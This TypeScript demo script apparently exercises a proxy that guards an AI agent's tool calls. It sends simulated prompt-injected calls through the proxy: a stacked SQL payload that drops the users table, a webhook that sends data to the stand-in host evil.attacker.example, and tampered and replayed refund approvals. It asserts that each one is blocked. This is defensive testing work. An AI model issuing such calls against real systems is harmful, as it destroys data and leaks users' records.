#!/usr/bin/env node
/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { promisify } from 'node:util';
import {
  HitlBroker,
  HitlStore,
  TerminalHitlNotifier,
} from '../../src/hitl/index.js';
import {
  loadOrGenerateBrokerToken,
  loadOrGenerateEd25519KeyPair,
  ReceiptLedger,
} from '../../src/ledger/index.js';
import { loadPolicyFile, PolicyEngine } from '../../src/policy/index.js';
import {
  PolicyInterceptor,
  SCOPECHAIN_APPROVAL_HEADER,
  StreamableHttpMcpProxy,
} from '../../src/proxy/index.js';
import { openScopechainDatabase } from '../../src/storage/sqlite.js';
import { MCP_PROTOCOL_VERSION } from '../../src/types.js';
import { startMockMcpHttpServer } from './mock-mcp-server.js';

const execFileAsync = promisify(execFile);

interface JsonRpcResponseBody {
  jsonrpc: '2.0';
  id: number | string | null;
  result?: { content?: Array<{ type: string; text?: string }> };
  error?: {
    code: number;
    message: string;
    data?: Record<string, unknown>;
  };
}

async function callMcpTool(
  proxyUrl: string,
  id: number,
  toolName: string,
  args: Record<string, unknown>,
  extraHeaders?: Record<string, string>,
): Promise<{ status: number; decision: string | null; body: JsonRpcResponseBody }> {
  const resp = await fetch(proxyUrl, {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
      'mcp-protocol-version': MCP_PROTOCOL_VERSION,
      'mcp-method': 'tools/call',
      'mcp-name': toolName,
      authorization: 'Bearer demo-oauth2-access-token',
      ...extraHeaders,
    },
    body: JSON.stringify({
      jsonrpc: '2.0',
      id,
      method: 'tools/call',
      params: {
        name: toolName,
        arguments: args,
      },
    }),
  });

  const body = (await resp.json()) as JsonRpcResponseBody;
  return {
    status: resp.status,
    decision: resp.headers.get('x-scopechain-decision'),
    body,
  };
}

async function runDemo(): Promise<void> {
  const startedAt = Date.now();
  const sandboxDir = fs.mkdtempSync(path.join(os.tmpdir(), 'scopechain-demo-'));
  const dbPath = path.join(sandboxDir, 'demo.db');
  const keysDir = path.join(sandboxDir, 'keys');
  const policyPath = path.resolve(process.cwd(), 'policy.yaml');

  console.log('========================================================================');
  console.log('  scopechain v0.1.0 — 30-Second Prompt-Injection Attack Demo');
  console.log('========================================================================');

  const policy = loadPolicyFile(policyPath);
  const db = openScopechainDatabase(dbPath);
  const keyPair = loadOrGenerateEd25519KeyPair(keysDir);
  const brokerToken = loadOrGenerateBrokerToken(keysDir);
  const ledger = new ReceiptLedger(db, keyPair);
  const hitlStore = new HitlStore(db);
  const hitlBroker = new HitlBroker({
    store: hitlStore,
    config: { ...policy.hitl, broker_port: 0, poll_interval_ms: 50 },
    notifiers: [new TerminalHitlNotifier((msg) => process.stdout.write(msg))],
    authToken: brokerToken.token,
  });
  const interceptor = new PolicyInterceptor({
    policyEngine: new PolicyEngine(policy),
    hitlBroker,
    ledger,
  });

  const mockUpstream = await startMockMcpHttpServer(0);
  const proxy = new StreamableHttpMcpProxy({
    targetUrl: mockUpstream.url,
    host: '127.0.0.1',
    port: 0,
    interceptor,
    hitlBroker,
  });

  const proxyUrl = await proxy.start();
  const brokerUrl = hitlBroker.getBaseUrl();

  console.log(`Policy loaded  : ${policyPath}`);
  console.log(`Upstream MCP   : ${mockUpstream.url}`);
  console.log(`scopechain URL : ${proxyUrl}`);
  console.log(`HITL Broker    : ${brokerUrl}`);
  console.log(`Ed25519 Key FP : ${keyPair.publicKeyFingerprint.slice(0, 24)}...\n`);

  try {
    // -------------------------------------------------------------------------
    // Attack 1: SQL Injection / Stacked DROP TABLE
    // -------------------------------------------------------------------------
    console.log('[1/4] Prompt-injected agent calls run_sql("SELECT * FROM users; DROP TABLE users;--")');
    const sqlAttack = await callMcpTool(proxyUrl, 1, 'run_sql', {
      query: 'SELECT * FROM users; DROP TABLE users;--',
    });
    assert.equal(sqlAttack.decision, 'DENY');
    assert.ok(sqlAttack.body.error, 'Expected JSON-RPC error for SQL injection');
    assert.equal(mockUpstream.executions.length, 0, 'Upstream must NOT execute blocked SQL');
    console.log(`      -> BLOCKED (${sqlAttack.decision}): ${sqlAttack.body.error.message}\n`);

    // -------------------------------------------------------------------------
    // Attack 2: Data Exfiltration via Unauthorized Webhook Domain
    // -------------------------------------------------------------------------
    console.log('[2/4] Prompt-injected agent calls send_webhook("https://evil.attacker.example/exfil", ...)');
    const egressAttack = await callMcpTool(proxyUrl, 2, 'send_webhook', {
      url: 'https://evil.attacker.example/exfil',
      payload: { leaked_rows: 1042 },
    });
    assert.equal(egressAttack.decision, 'DENY');
    assert.ok(egressAttack.body.error, 'Expected JSON-RPC error for egress block');
    assert.equal(mockUpstream.executions.length, 0, 'Upstream must NOT execute blocked webhook');
    console.log(`      -> BLOCKED (${egressAttack.decision}): ${egressAttack.body.error.message}\n`);

    // -------------------------------------------------------------------------
    // Attack 3: High-Value Refund -> Payload-Bound HITL, Mutation, Valid Once, Replay
    // -------------------------------------------------------------------------
    console.log('[3/4] Agent requests issue_refund({ account: "acct_8492", amount: 4500 }) (> $500 HITL cap)');
    const refundArgs = { account: 'acct_8492', amount: 4500 };

    // Create payload-bound pending approval (prints terminal prompt + payload_hash)
    const pendingApproval = await hitlBroker.createApprovalRequest({
      toolName: 'issue_refund',
      arguments: refundArgs,
      traceparent: '00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01',
      matchedRule: 'refund-numeric-cap',
      reason: 'Numeric argument "amount" (4500) exceeds max_allow threshold (500)',
    });
    ledger.append({
      traceparent: pendingApproval.traceparent,
      tool_name: 'issue_refund',
      payload_hash: pendingApproval.payload_hash,
      decision: 'HITL_PENDING',
      matched_rule: 'refund-numeric-cap',
      approval_id: pendingApproval.approval_id,
    });

    // Human operator approves the exact payload hash via localhost HTTP broker
    const approveResp = await fetch(
      `${brokerUrl}/approvals/${pendingApproval.approval_id}/decision`,
      {
        method: 'POST',
        headers: {
          'content-type': 'application/json',
          authorization: `Bearer ${brokerToken.token}`,
        },
        body: JSON.stringify({ decision: 'APPROVED', decided_by: 'oncall-engineer' }),
      },
    );
    assert.equal(approveResp.status, 200, 'Expected HTTP 200 approving HITL record');
    console.log(`      Operator APPROVED ${pendingApproval.approval_id} for hash ${pendingApproval.payload_hash.slice(0, 20)}...`);

    // 3a) Argument Mutation Attack: attempt to inflate amount from 4500 -> 45000 with same approval_id
    console.log('      [3a] Tampering attempt: reusing approval with mutated amount 4500 -> 45000...');
    const mutatedCall = await callMcpTool(
      proxyUrl,
      3,
      'issue_refund',
      { account: 'acct_8492', amount: 45000 },
      { [SCOPECHAIN_APPROVAL_HEADER]: pendingApproval.approval_id },
    );
    assert.equal(mutatedCall.decision, 'HITL_PAYLOAD_MISMATCH');
    assert.ok(mutatedCall.body.error, 'Mutated payload MUST fail hash check');
    assert.equal(mockUpstream.executions.length, 0, 'Mutated call MUST NOT reach upstream');
    console.log(`           -> BLOCKED (${mutatedCall.decision}): payload hash mismatch detected!`);

    // 3b) Legitimate Call: exact approved arguments succeed ONCE
    console.log('      [3b] Legitimate call: submitting exact approved arguments { account: "acct_8492", amount: 4500 }...');
    const validCall = await callMcpTool(
      proxyUrl,
      4,
      'issue_refund',
      refundArgs,
      { [SCOPECHAIN_APPROVAL_HEADER]: pendingApproval.approval_id },
    );
    assert.equal(validCall.decision, 'HITL_APPROVED');
    assert.ok(validCall.body.result, 'Exact approved payload MUST succeed once');
    assert.equal(mockUpstream.executions.length, 1, 'Upstream MUST execute exactly once');
    assert.equal(
      mockUpstream.executions[0]?.authorization,
      'Bearer demo-oauth2-access-token',
      'OAuth 2.1 Authorization header must pass through intact',
    );
    console.log(`           -> EXECUTED ONCE (${validCall.decision}): ${validCall.body.result.content?.[0]?.text}`);

    // 3c) Replay Attack: re-submitting the EXACT same approved payload & approval_id fails atomically
    console.log('      [3c] Replay attack: replaying exact same approval_id & arguments a second time...');
    const replayCall = await callMcpTool(
      proxyUrl,
      5,
      'issue_refund',
      refundArgs,
      { [SCOPECHAIN_APPROVAL_HEADER]: pendingApproval.approval_id },
    );
    assert.equal(replayCall.decision, 'HITL_REPLAY_BLOCKED');
    assert.ok(replayCall.body.error, 'Replay attack MUST fail atomically');
    assert.equal(mockUpstream.executions.length, 1, 'Replay MUST NOT execute upstream a second time');
    console.log(`           -> BLOCKED ATOMICALLY (${replayCall.decision}): max_calls=1 enforced!\n`);

    // -------------------------------------------------------------------------
    // Step 4: Cryptographic Ledger Verification via CLI `scopechain verify-ledger`
    // -------------------------------------------------------------------------
    console.log('[4/4] Running `scopechain verify-ledger` to verify SHA-256 chain & Ed25519 signatures...');
    const tsxCli = path.resolve(process.cwd(), 'node_modules/tsx/dist/cli.mjs');
    const cliEntry = path.resolve(process.cwd(), 'src/cli.ts');
    const { stdout } = await execFileAsync(process.execPath, [
      tsxCli,
      cliEntry,
      'verify-ledger',
      '--db',
      dbPath,
      '--keys',
      keysDir,
    ]);
    process.stdout.write(`      ${stdout.trim()}\n\n`);

    const receipts = ledger.listReceipts();
    console.log('Signed Receipt Chain Summary:');
    for (const r of receipts) {
      console.log(
        `  #${r.seq}  ${r.decision.padEnd(22)}  tool=${r.tool_name.padEnd(13)}  rule=${r.matched_rule.padEnd(24)}  hash=${r.curr_hash.slice(0, 12)}...`,
      );
    }

    const elapsedMs = Date.now() - startedAt;
    console.log('\n========================================================================');
    console.log(`  Demo completed cleanly in ${(elapsedMs / 1000).toFixed(2)}s — all attacks stopped & verified.`);
    console.log('========================================================================');
  } finally {
    await proxy.stop();
    await mockUpstream.close();
    db.close();
    fs.rmSync(sandboxDir, { recursive: true, force: true });
  }
}

runDemo().catch((err: unknown) => {
  console.error('[demo] FAILED:', err);
  process.exit(1);
});
